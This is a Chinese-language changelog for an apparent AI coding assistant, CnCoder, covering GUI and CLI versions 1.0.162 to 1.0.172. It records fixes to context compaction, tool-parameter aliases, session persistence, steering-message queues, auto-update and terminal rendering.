CLI 交互/单次任务模式下，工具调用此前无任何输出（`ToolExecuted` 事件定义了但核心从未发送）。修复：`run_single` 的工具执行循环现在发送 `ToolCallStarted`（显示正在执行的工具与参数）与 `ToolExecuted`（携带工具输出内容）事件；CLI 以"工具调用块"形式渲染工具输出（字符安全截断 600 字符，防止 UTF-8 边界 panic），实时可见工具做了什么、返回了什么 [agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs) / [main.rs](file:///e:/develop/cncoder/crates/cncoder-cli/src/main.rs)

## [GUI 1.0.172] - 2026-08-30

### 严重修复：上下文压缩后任务总结与前面任务不相关 / 任务提前结束

> 触发场景：长会话压缩后，Agent 输出一段与原始任务无关的通用结束语，导致"修了一半"就停。根因是压缩路径为保持"任务连续性"注入的续行消息逻辑错误——普通压缩路径没有保留「原始用户任务目标」，压缩后模型看不到最初的任务目标，依据残存的片段自行"认为任务已完成"。

- **压缩前先捕获「原始任务目标」**。在 `step_compact` 前提取第一条非工具 `user` 消息作为硬性目标（截断到 500 字符），不再依赖后续环境去看历史。[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)
- **压缩前生成「确定性系统进度摘要」**。复用 `generate_progress_summary`，压缩前同步产出当前任务树 / 关键文件 / 已完成工作，与 LLM 摘要互补。
- **增强强制续行消息**。把「原始任务目标 + 压缩摘要 + 系统进度摘要 + 最近工具结果」一并注入续行 reminder，并显式要求：若摘要/目标提到“待执行 / 计划执行 / 下一步”，必须先执行，不得跳过；最终总结必须准确反映本次实际完成的工作，不得输出无关通用结束语；只有确认所有需求满足、修改验证通过才可停止。
- 同时压缩完成后 emit `CompactionPerformed.source`（尾部最多 30 条被裁消息快照），供前端懒加载查看原始消息（#7）。

### Bug 修复：search_in_file 工具的 `pattern` / `query` 参数兼容

`search_in_file` schema 的 `required` 只声明了 `query`，导致 LLM 偶发用 `pattern` 传参时被 schema 拒绝而首次调用失败。修复：`required` 置空（执行器已有 `pattern → query → search` 优先级解析回退），并新增回归测试 `test_search_in_file_pattern_query_alias` 验证 `pattern` / `query` 与缺参报错三种情况。[registry.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/registry.rs) / [executor.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/executor.rs)

### 新功能：B 组低优先级改进（#5/#7/#8/#10）

- **#7 压缩卡片懒加载——查看被压缩的原始消息**。压缩卡片新增「查看被压缩的原始消息」入口，按需展开尾部最多 30 条（role + 截断内容）被裁消息，压缩过程对用户可见可回溯。
- **#8 会话/消息引用跳转**。djb2 哈希为 user/assistant 消息生成稳定锚点 `#msg-<id>`；监听 `hashchange` 自动滚动定位 + 短暂高亮；每条消息带「复制跳转链接」按钮，支持跨消息定位。[chatTransformers.ts](file:///e:/develop/cncoder/gui/src/utils/chatTransformers.ts) / [ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx)
- **#5 编辑冲突检测**。`computeFileEditWarnings` 对 edit 类工具调用做 file→edits 追踪，同一文件被重复修改时在工具卡片显示黄色「潜在冲突」提示（含此前修改次数），提前规避多轮编辑位置重叠。
- **#10 repo_map 失效事件**。`notify` 递归监听项目根（排除 `target`/`node_modules`/`.git`/`.cncoder` 等），900ms 去抖合并后 emit `repo_map_invalidated`；新增 `codegraph_refresh` 命令重建 CodeGraph 索引；前端 `useRepoMapInvalidation` 弹出「刷新索引」toast，完成后提示符号数。[fs\_watch.rs](file:///e:/develop/cncoder/gui/src-tauri/src/fs_watch.rs) / [useRepoMapInvalidation.ts](file:///e:/develop/cncoder/gui/src/hooks/useRepoMapInvalidation.ts)

## [GUI 1.0.171] - 2026-08-30

### 新功能：参照 Pi 项目的后续改进（C 缓存微优化 + A 组中优先级）

> 本版本实现了对照 pi-app 分析中列出的 C 与 A 组核心项，并打通配置持久化闭环。

- **C. 缓存微优化：避免污染 Tier1 静态前缀**。`forced_continue_msg` / `progress_summary` 不再作为 `system` 插到消息队首（位置 0，会使 Tier1 哈希每轮变动、破坏整段静态前缀缓存），改为插入动态后缀之前；在保证模型能看到靠后提醒的前提下，显著提升 prompt cache 命中率。
- **A1.** **`/compact`** **手动压缩命令**。暴露 `compress_context` Tauri 命令：Agent 运行态时以软中断（`SoftInterruptSource::ManualCompact`）进队列、在迭代边界统一走 `step_compact`；空闲态时直接调用共享的 `ContextManager::compact_conversation_direct` 一次性语义摘要。手动与自动压缩语义一致，支持可选 user directives 自定义压缩指令。[context.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/context.rs)
- **A2.** **`ask_user`** **多模态 ExtensionUi**。扩展 `ask_user` schema 支持 `ask_kind=select`（默认，选项单选）/ `confirm`（确认/取消）/ `input`（单行文本）/ `editor`（多行编辑）；后端 `ApprovalRequired` 携带 `kind + submissionSchema`，前端 `ChatPanel` 按 kind 渲染 combobox / 文本框 / 多行编辑器，取代原固定确认卡片。[registry.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/registry.rs)
- **A3. ExtensionUi 双向结构化回填**。`submit_user_input` 除纯字符串外支持提交字段化对象（按 `submission_schema` 序列化），Agent 收到结构化答案而非仅文本，与 A2 配套。
- **A4.** **`auto_review`** **子 Agent 自动编排**。借鉴 pi 的 ModeAgent/PlanCheck：任务产生最终答复前自动触发 `execute_review`（Security / Performance / Maintainability 维度）子代理校验后回写小结；配置开关 `auto_review`（默认关，避免额外模型成本，需配置 `SubagentManager`）。后端 `AgentLoopConfig.auto_review` 已贯通持久化与运行时。[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)

## [GUI 1.0.170] - 2026-08-30

### 新功能：QueuedMessages 队列化 —— Agent 运行中可连续发多条补充消息（steering）

> 用户青睐的一项功能：Agent 执行任务过程中，不再只能干等 `done`，而是可以在运行中输入多条消息，实时 steering/followUp，由 Agent 在当前任务的下一个安全点（迭代边界 / 工具执行后）处理。

- **后端：新增** **`queue_user_steer`** **Tauri 命令**。复用既有 `soft_interrupt` 软中断队列，把用户补充消息写入队列（`SoftInterruptSource::UserMessage`），返回该会话当前待处理条数；session_id 为空时回退到当前全局会话。[lib.rs](file:///e:/develop/cncoder/gui/src-tauri/src/lib.rs)
- **后端：新增迭代边界注入** **`drain_steering_queue`**。每次推理开始前消费队列并注入补充消息；配合既有 G14 工具后置注入，覆盖「非工具路径」也能及时响应。用户来源统一以 `role:user` 注入（模型当作新指令回应）、系统通知仍为 `system`，通过共享方法 `inject_soft_interrupts` 保证注入语义一致。[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)
- **前端：运行中可发消息入队**。`handleSend` 运行分支不再排队等任务结束后自动发送，而是调用 `invoke("queue_user_steer")` 实时 steering；输入框在运行中保持可发送。[ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx)
- **前端：补充消息队列面板**。在输入框上方展示每条补充消息的状态（排队中 / 已发送 / 发送失败）与待处理计数；Agent 产出新内容时推进为「已发送」，任务结束或切换会话时自动清空，避免串到别的会话。
- **与** **`send_message`** **的关系**：`send_message` 仍为「立即打断并新起一轮」；steering 为「当前任务内从安全点插入指令」，二者互补。

## [GUI 1.0.169] - 2026-08-30

### 严重修复：API 密钥全变成 \*\** 号（密钥管理失效）

- **`get_config`** **命令用** **`mask_secret`** **把所有密钥 mask 成** **`"***"`**：前端 `Settings.tsx` 里 API key 输入框虽然有 `type="password"` + 点击切换 `show/hide` 逻辑，但后端返回的配置里密钥值已经是固定的 `"***"` 字符串。用户不管点多少次"显示"按钮，看到的永远是三个星号。删除 mask_secret 调用，直接返回原始密钥值。前端 `type="password"` 默认隐藏 + 点击"显示"后可见的机制已经足够提供安全 UI。

### 严重修复：上下文压缩后任务突然结束

> 触发场景：一次 55 轮、89 次工具调用的长会话中，run_command 执行 simulation 脚本 → 触发上下文压缩 → 压缩后 Agent 调用 list_directory（用了 `file_path` 参数失败、重试 `path` 成功）→ Agent 返回一段总结文本 → **任务突然结束**。用户要求的"执行脚本→发现问题→修复"全部没做。

根因链（两处独立问题叠加）：

- **`forced_continue_msg`** **是固定文本、没引用** **`compacted_summary`**：压缩摘要（LLM 自己写的"到目前为止做了什么"）生成后存在 `context.compacted_summary` 里，但 `step_compact` 注入的继续执行提醒是硬编码的固定文本，完全没包含摘要内容。LLM 压缩后失忆——它只看最后几条消息（list_directory 成功），忘了之前还写了 simulation 脚本没执行，以为任务就是"看目录"。修复：把 `compacted_summary` 直接嵌入 forced_continue_msg，让模型能回忆起挂起的工作。
- **`should_continue`** **给 LLM 的自省机会只有 1 次**：压缩后 LLM 第一次返回纯文本 → stop_reminder 注入 → `stop_reminder_injected=true` → LLM 第二次还是返回纯文本 → `should_continue = (...) && !true = false` → **直接 break 循环结束**。修复：新增 `compaction_tolerance_remaining: u8` 计数器（压缩后设为 3），在归零前 **强制 continue** 且豁免 stop_reminder 检查。给 LLM 3 次额外机会回忆起压缩前的挂起任务。

### 上下文压缩管线深度改进：结构化保留 todo / 计划 / 任务树

> 用户反馈："压缩前要把已经有上下文的核心内容如 todo 等要完整保留下来。哪些要压缩掉、哪些需要保留，要做合理的取舍。"

改进了压缩管线的**分层保留策略**，参考优秀 Agent 项目的实践：

- **compact_with_llm 摘要输入**：原代码对所有对话消息统一 `take(300)` 截断 → 一个 5 条的 todo 列表肯定被截断！现改为：关键状态类消息（含 `"任务列表已更新"` / `"[x]"`+`"[ ]"` 状态标记 / `"[PLAN]"` / `"[TASK_TREE]"` 标记）**完整保留不截断**，其他放宽到 800 字符。
- **compact_with_llm 摘要 prompt 重写**：从泛泛的"保留关键信息"改为**明确的保留/压缩分层**：
  - 【必须完整保留】todo 列表/任务清单 → 原样 Markdown 清单，保留状态标记和优先级
  - 【必须保留】话题目标、决策、已完成/未完成工作、技术细节
  - 【可以压缩】早期已被覆盖的探索性工具结果、重复思考、大文件中间部分
- **snip_compact_if_needed 裁剪层**：新增两处关键状态保护：
  - assistant 消息里 tool_calls 包含 `todo_write` / `plan_mode` / `task_write` → 完整保留（arguments JSON 里有完整 todo 列表）
  - tool 消息里包含关键状态标记（`"任务列表已更新"`、`"[x]"`+`"[ ]"`、`"[PLAN]"`、`"[TASK_TREE]"`）→ 完整保留（原逻辑统一截断到 100 字符）

### 压缩过程透明化：压缩摘要独立卡片展示（借鉴 pi-app TimelineSummary）

> 背景：此前 `compaction` 事件前端只是 `flushAssistant()` 丢弃，用户对"上下文被压缩了、压缩后丢了什么"完全不可见。长任务（如 55 轮、89 次工具调用）压缩后任务无端中断时，用户无从判断是否还有挂起工作。

借鉴 pi-app `@earendil-works/pi-coding-agent` 的 **TimelineSummary 独立消息**与 `parseCompactionSummary` 结构化分离思路：

- **后端** **`AgentStreamEvent::CompactionPerformed`** **新增** **`summary: Option<String>`**：发送上下文压缩事件时把 `context.compacted_summary`（LLM 压缩摘要）随事件带上。[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L859) / [agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L13679)
- **Tauri 事件透传**：lib.rs 实时路径与两处会话历史回放路径均把 `summary` 放入事件 data（历史回放点直接用 `summary.unwrap_or_default()`），CLI 也打印摘要首行。[lib.rs](file:///e:/develop/cncoder/gui/src-tauri/src/lib.rs#L2176)
- **前端新增** **`compaction_summary`** **显示项类型**：`useAgent` 提取后端 `summary` 字段；`chatTransformers` 不再丢弃 compaction 事件，而是生成可折叠的摘要卡片。[chatTransformers.ts](file:///e:/develop/cncoder/gui/src/utils/chatTransformers.ts)
- **`summary.ts`** **新增** **`parseCompactionSummary`**：解析压缩摘要中的 `<read-files>` / `<modified-files>` 结构化标签，把「压缩前正文」「已读取文件」「已修改/新增文件」分层返回。[summary.ts](file:///e:/develop/cncoder/gui/src/utils/summary.ts)
- **`ChatPanel`** **新增** **`CompactionSummaryCard`**：默认折叠，展开后分三区展示（正文 Markdown + 已修改文件 + 已读取文件），用户一眼看到压缩保留了哪些关键信息、避免重复读取。

### 工具调用成功率：参数别名弹性改造

> 触发场景：用 csip-php 项目实际测试 CnCoder 的工具调用能力时，发现 LLM 对"文件路径类"工具的参数名命名不一致——有的写 `path`，有的写 `file_path`；有的写 `old_str`，有的写 `old_string`。schema 层虽已同时声明多个 key，但 executor 层只用 `get_string_arg(args, "path")` 硬编码查主键，导致 LLM 用别名时 executor 找不到参数直接报错，**一次调用失败、浪费往返**。

- **executor 层新增 7 个 alias-fallback helper**：`get_path_arg`（path→file_path）、`get_optional_path_arg`、`get_old_str_arg`（old_str→old_string）、`get_new_str_arg`（new_str→new_string）、`get_source_arg`（source→src）、`get_destination_arg`（destination→dst）、`get_pattern_arg`（pattern→query→search）。优先查主键、找不到自动 fallback 到别名。
- **executor 层 36 处硬编码替换**：17 处必需路径参数、7 处可选路径参数、4 处 old/new_str、4 处 source/destination、4 处 pattern/query 全部改用 helper，附带的 `.map_err(|_| ToolError::InvalidArguments {...})` 块一并移除（helper 自带统一错误消息）。
- **registry schema 层 9 个工具补声明别名 properties**：edit_file、multi_edit 加 old_string/new_string；move_file、copy_file 加 src/dst；search_files、search_content、grep_search、web_search、search_in_file 加 query/search。required 数组仍只声明主键，避免两个参数同时传导致 JSON Schema required 校验冲突。

### 严重修复：会话持久化断裂

- **`session_file_path`** **UUID 校验拦截新格式会话保存**（根因）：`generate_session_id()` 已将会话 ID 改为 `{项目文件夹名}_{YYYYMMDDHHMMSS}` 可读格式（如 `cncoder_20260829143000`），但 `SessionStore::session_file_path()` 仍强制 UUID 格式校验。所有新建会话的 `save_data()`/`save()`/`load()`/`delete()` 调用都会返回"无效的会话 ID 格式"错误，导致会话 JSON 文件从未被写入磁盘。修复：UUID 校验改为 **合法文件名字符校验**（禁止路径分隔符 `/\`、Windows 非法字符 `:*?"<>|`、`.`/`..`），同时保持路径遍历防护。
- **`compact_oversized`** **只扫描 UUID 格式文件**：后台压缩超大历史会话时用 `Uuid::parse_str` 过滤，新格式会话永远不会被压缩。修复：去掉 UUID 过滤，所有 `.json` 文件都进入大小检查。
- **`SessionId`** **仍包装** **`Uuid`**：`Session` 内部的 `SessionId(pub Uuid)` 在 `from_data()` 恢复非 UUID 的 `SessionData.id` 时，`unwrap_or_else(SessionId::new())` 会生成全新随机 UUID，彻底丢失原始可读 ID，`to_data()` 后又回写成 UUID 格式。修复：`SessionId` 改为包装 `String`，`from_data()` 直接保留原始 id，`parent_session_id` 同理。

### 自动更新机制

- **Gitee Release 版本检查**：应用启动后自动从 Gitee API 抓取最新 release tag，与当前版本比对，判断是否需要更新。
- **后台下载 + 原子落盘**：下载安装包到临时 `.part` 文件，完成后校验大小并原子重命名为目标文件，避免半成品。
- **安装脚本 + 自杀重启**：下载完成后生成 PowerShell 安装脚本，主程序退出后自动执行安装并重启。
- **设置页更新 Tab**：新增"更新"设置 Tab，支持自动更新开关（默认允许）、手动检查、手动下载、手动安装三个按钮。
- **帮助按钮绿色徽章**：下载完成后"帮助"按钮右上角显示绿色小圆点 "1"，hover 显示"更新已就绪，重启本项目更新"。
- **单一状态源**：仅通过 `update_pending.json` 一个状态文件标记待安装状态，避免锁文件/版本判定/清理时机互相打架导致无限重启。
- **跨平台保护**：`install_update` 仅 Windows 平台可用，其他平台返回不支持提示，编译时条件编译避免无效代码。

> CLI 独立版本（`cncoder` 命令行工具，安装包位于项目 `dist_cli/`，与 GUI 主程序版本号解耦；每次修改都会递增包版本号以便识别是否新版，本次发布 CLI 1.0.168）。

## [GUI & CLI 1.0.168] - 2026-08-29

### CLI 修复

- **`cncoder-server`** **编译失败**：`handlers/session.rs` 中 `SessionData` 构造器遗漏 `iteration_count` 和 `tool_call_decisions` 字段，release build 报 `E0063`。补齐后全 crate 链编译通过。

### 通用

- **会话 ID 由 UUID 改为可读格式**：`generate_session_id()` 取代 `Uuid::new_v4().to_string()` 成为持久化会话 ID 的标准生成器，格式为 `{项目文件夹名}_{YYYYMMDDHHMMSS}`（本地时间，精确到秒），项目文件夹名取 `root_path` 的最后一段并过滤 Windows 非法文件名字符（`/\:*?"<>|` → `_`）。同一秒内同项目不会生成重复 ID；root_path 为空时退化为 `session_YYYYMMDDHHMMSS`。函数在 `cncoder-core::session_store` 模块公开，并导出到 crate 根 `cncoder_core::generate_session_id(Option<&Path>)`。**已替换的调用点**：CLI main.rs 全部 5 处、GUI lib.rs 全部 4 处、cncoder-server session handler 1 处、session_store.rs 测试 3 处。

### GUI 新增

- **设置窗口改为 Tab 页打开**：设置面板不再以独立模态窗口弹出，改为在 Editor Tab 栏以工具 Tab 形式打开（类似子智能体视图），与文件编辑区同层浏览。打开方式：`Ctrl+,` 快捷键、标题栏齿轮按钮、命令面板（`Ctrl+Shift+P` → "打开设置"）。实现：`Settings.tsx` 从右侧模态覆盖层改为普通容器组件，外层改为 `h-full w-full flex flex-col` 以填满 Tab 容器；`Editor.tsx` 新增 `toolComponent === "Settings"` 分支；`Layout.tsx` 移除 `Settings` 模态挂载，统一派发 `open-tool-tab` 事件；Tab 持久化逻辑过滤工具 Tab，避免下次启动恢复时出现空路径。
- **语音输入主动申请麦克风权限**：点击输入框右侧麦克风按钮时，先通过 `navigator.mediaDevices.getUserMedia({ audio: true })` 主动触发系统原生权限弹窗，授权成功后再启动 Web Speech API 的 SpeechRecognition 识别会话，停止录音/识别结束/报错时正确释放 MediaStream（`getTracks().forEach(t => t.stop())`）归还资源。拒绝权限时 Toast 提示"麦克风权限被拒绝，请在系统隐私设置中允许本应用使用麦克风后重试"。
- **系统通知主动申请权限**：每次发送系统通知（任务完成、等待用户交互）前，主动调用 `ensureNotificationPermission()` 向 Windows 请求通知权限，确保首次遇到通知场景时自动触发系统授权弹窗，而非只在应用启动时静默检查一次。权限授予后继续发送 `notification:notify`，被拒绝时静默降级为应用内右下角 Toast 弹窗。

### GUI 调整

- **任务进度条分割线细化**：聊天内容区底部 TaskProgressBar 上边线由 `border-border/60` 改为 `border-border/40`，同时下方输入区上边线也统一为 `border-border/40`，两条边线现在等细等灰，视觉更低调。

## [GUI & CLI 1.0.167] - 2026-08-29

### CLI 新增

- **终端 Markdown 美化渲染**：CLI 输出不再直接打印 markdown 源码，而是实时渲染为终端友好格式——标题加粗高亮、列表转为 `•` 项目符号、有序列表彩色序号、引用加灰色竖线前缀、分割线化为一条横线、代码块整段变暗、代码围栏（` ``` `）本身隐藏，并剥离行内 `**`、`` ` ``、`[]` 等标记符。**实现**：新增 `MarkdownFormatter` 按行缓冲渲染器，接入交互模式的事件流（`process_agent_events`）、简化循环的流式收集（`collect_stream`）、兜底答案打印与 `-p`/`--headless` 模式输出。渲染器感知终端：**在真实终端输出 ANSI 彩色**，在管道/重定向时输出**纯净文本**（不混入转义序列）。同时修复 `-p` 模式结果**重复打印两次**的缺陷（headless 内部与主流程各打印一次，现统一由主流程输出一次）。

## [GUI & CLI 1.0.166] - 2026-08-29

### CLI 新增

- **交互模式流式输出**：CLI 交互模式现在会**边推理边实时打印输出**，不再等任务结束后一次性显示答案。**实现**：`run_single()` 所用的推理路径 `infer_stream` 在收到内容 Token 时，实时通过事件通道转发 `Token` 事件（与 GUI `run()` 的 `collect_stream` 行为一致）；CLI 的事件消费循环收到即打印。同时成功分支仅在**未流式输出内容**时兜底打印 `run_result.message`，避免与流式内容重复。实测：输入"检查当前项目是否是一个PHP项目"后，结论与判断过程实时逐字出现，随后正常显示工具调用统计并退出。

## [GUI & CLI 1.0.165] - 2026-08-29

### CLI 修复

- **交互模式在路由提示后无任何输出**：输入内容（如"检查当前项目是否是一个PHP项目"）后只输出 `[路由] 提供商: mimo, 模型: mimo-v2.5`，之后一直无响应、看不到任何回答。**根因**：交互模式复用 `run_single()`，而 `run_single` 的推理路径 `infer_stream` 全程**不通过事件通道输出内容**，答案只保存在返回的 `RunSingleResult.message` 中；同时事件通道因 ToolExecutor 持有 Sender 克隆而永不会关闭。CLI 的 `process_agent_events` 在 `rx.recv().await` 上无限阻塞，永远走不到打印答案的那一步。**修复**：① 新增 `oneshot` 完成信号并在 `tokio::select!` 中监听，`run_single` 结束后进入带 2 秒超时的"排空"阶段再退出，彻底解除无限阻塞；② 成功分支显式打印 `run_result.message`（即最终回答）。实测：CLI 能完整输出"任务已达成，当前项目 /csip-php 确实是一个 PHP 项目"的总结，不再卡死。

## [GUI & CLI 1.0.164] - 2026-08-29

### CLI 修复

- **`/models`** **命令不显示模型名**：仅输出模型提供商，缺失可用模型列表与切换命令示例。根因：`ProviderConfig` 创建后未回填 `available_models`，导致默认模型无法在 Provider 的可用列表中找到。修复：在 `config.rs` 与 `headless.rs` 各 branch 中回填 `provider_config.available_models`。现在 `/models` 与 `models` 子命令会按提供商分组列出全部可用模型，并输出 `/model <名称>` 与 `/set model <名称>` 切换示例。
- **CLI 路由后卡死无输出**：无论输入什么，只输出 `[路由] 提供商: Ecloud, 模型: minimax-m2.5` 后无下文。根因：路由器的 `available_models` 为空，模型与提供商映射失败，退化为固定默认路由。修复后的默认模型能正确路由到对应提供商（冒烟测试实测：正确路由 SCNet/DeepSeek-V4-Flash、读取文件并输出摘要，无卡死）。
- **`/diagnostics`** **报"未知命令"**：导入内置 `SlashCommand` 分发逻辑，`/diagnostics`、`/verify`、`/security`、`/refactor`、`/explain`、`/optimize`、`/tests`、`/docs`、`/fix`、`/commit` 等此前未被 CLI 分发、会误报"未知命令"的命令现在会被渲染为自然语言指令交由完整 AgentLoop 执行。
- **`/progress`** **也报"未知命令"**：`/progress` 与 `/status` 归为同一 `SlashCommand::Progress`，但 CLI 只有 `/status` 原生实现。修复：为 `/progress` 增加 `/status` 别名，走原生状态展示。
- **自定义命令被误杀**：未内置识别的 `/xxx` 会被 `SlashCommand::parse` 归为 `Custom`，此前落入"未知命令"分支并被吞掉，导致用户配置的自定义命令无法执行。修复：`Custom` 改为优先走已注册自定义命令的渲染与执行逻辑，未注册才提示未知。
- **启动确认**：交互模式下未显式指定项目根目录（未用 `--project` 或 config 未设 `project_root`）时，弹出启动确认——询问是否将当前目录作为项目根目录（可输入新路径），并展示安全沙箱网络/严格模式配置。仅标准终端交互会话触发，不影响 headless/单次任务/子命令。

### GUI 修复

- **ask_user 内容重开后选项消失**：任务中的"需要你确认"卡片在实时流中正常，但关闭 App 重开后卡片显示为空、无可用选项。根因：后端 `get_session`/`resume_session` 反序列化事件时只输出 `arguments` 字段，而前端 `rebuildDisplayItemsFromEvents` 只读取 `tool_args`。修复：后端两处 `ToolCallStarted` 序列化同时输出 `tool_args`；前端改为读取 `tool_args ?? arguments`，保证重开重放时 question 与 options 完整还原。

## [GUI & CLI 1.0.163] - 2026-08-29

### 界面修复

- **ask_user 确认卡片 Markdown 渲染**：需要用户确认的内容（如项目审计报告）在 GUI 中以纯文本显示，Markdown 格式（标题、粗体、列表、emoji）均未渲染。根因：`AskUserCard` 组件的 question 字段用普通 `<p>` 标签渲染，未走 `MarkdownRenderer`。修复：改为使用 `<MarkdownRenderer content={item.question} preprocess />`。
- **上下文压缩提示重复**：压缩触发时连续输出两句提示（"上下文接近/超过限制..." 和 "正在执行上下文压缩..."）。根因：`agent.rs` 有两处 Warning 事件发送。修复：移除第一处，保留第二处并精简为"正在执行上下文压缩，请稍候..."。
- **任务总结实时显示不完整，重开后才显示完整内容**：任务正常完成时 GUI 只显示部分内容（如"等一下..."），关闭重开后才看到完整的任务总结（如"完成。Lint 提示..."）。**根因**：Agent 的 Token 事件用 	ry_send 发送，通道满时会被丢弃（后端日志有 "Token 事件因通道满被丢弃"），导致前端实时累积的 Token 内容被截断。而 InferenceComplete.content 是后端完整收集的最终文本，被持久化到 event 文件中。前端 inference_complete 处理逻辑有 !hasPendingContent 条件——只有在没有累积 Token 时才用 InferenceComplete.content 补全。实时运行时 Token 已累积 → 跳过 → flush 出截断内容；重开后 Token 事件已被持久化剔除 → 没有累积 → 用完整 content。**修复**：两处（  
  ebuildDisplayItemsFromEvents 和 ppendEvents）都移除 !hasPendingContent 条件，只要 InferenceComplete.content 有效就替换 Token 累积内容，因为 InferenceComplete.content 是权威的完整输出。
- **无意义任务进度步骤**：当 Agent 未输出明确的任务步骤标记（如 StepMarker）时，代码会基于迭代次数生成无意义的兜底步骤（"步骤 1、步骤 2...步骤 13"），严重误导用户。修复：移除兜底步骤生成逻辑，前端正确显示真实状态。
- **Tokens 数字千分位格式化**：`📊 本轮对话` 统计行中的 tokens 数字（如 2458071）没有千分位分隔符，不直观。修复：后端 `lib.rs` 新增 `fmt_num()` 辅助函数，两处 session_stats 格式化改为使用千分位；前端 `chatTransformers.ts` 已使用 `toLocaleString()` 无需修改。

### 修复汇总（v1.0.162 延续）

- CLI headless 模式运行时无响应（SessionData 缺少新字段导致编译失败）
- CLI `/models` 命令只显示提供商名，缺失可用模型列表和切换命令示例

## [GUI & CLI 1.0.162] - 2026-08-30

### 重大修复

- **write_file 接受/拒绝状态持久化**：关闭 App 后重新打开，之前点击"全部接受"或"拒绝"的工具调用又恢复为未接受状态。根因是前端 accept/reject 只修改内存 state，未持久化到后端。修复：新增 `save_tool_call_decisions` Tauri 命令，前端每次 accept/reject 操作后立即调用后端保存到 session 文件；后端 `resume_session` 返回值新增 `toolCallDecisions` 和 `iterationCount` 字段；前端恢复会话时读取并恢复这两个状态。
- **模型连接状态显示"未连接"误报**：minimax-m2.5、GLM-5-Base 等能正常工作的模型在右下角状态栏显示"未连接"。根因是 health_check 使用 `max_tokens=1` 对某些 provider 不兼容（返回空响应或错误）。修复：改为 `max_tokens=10`（与 provider_doctor.rs 测试一致），并验证响应内容非空才算连接成功。
- **上下文压缩后任务突然结束**：Agent 在上下文压缩后直接终止，未继续执行剩余任务。根因：压缩后 Agent 的 state machine 可能误判任务完成。修复：在 `agent.rs` 的 `step_compact` 后注入强制继续提醒（`forced_continue_msg`），显式指示模型根据压缩摘要继续执行。
- **切换 Session 后状态栏数据未恢复**：从 D1 切换到 D2 再切回 D1 时，Tokens/Ctx/Iter 数据清零未恢复。根因：后端 `resume_session` 未恢复 `current_iteration_count` 和 `current_tool_call_decisions` 到 AppState；`useAgent` hook 未导出 `setCurrentIteration`。修复：`resume_session` 中恢复这两个字段到 AppState，返回值中包含 iterationCount 和 toolCallDecisions；useAgent 导出 setCurrentIteration；前端 ChatPanel 恢复会话时调用 agent.setCurrentIteration 和 setToolCallDecisions。

### 架构改进

- **SessionData 扩展**：`SessionData` 新增 `iteration_count: usize` 和 `tool_call_decisions: HashMap<String, String>` 字段（均带 `#[serde(default)]` 向后兼容）。
- **AppState 扩展**：新增 `current_iteration_count: Arc<RwLock<usize>>` 和 `current_tool_call_decisions: Arc<RwLock<HashMap<String, String>>>` 运行时状态。
- **持久化点覆盖**：所有 session 保存路径（周期保存、中断保存、Agent 完成/失败保存、分支保存、窗口关闭保存、增量保存）均已包含 iteration_count 和 tool_call_decisions。
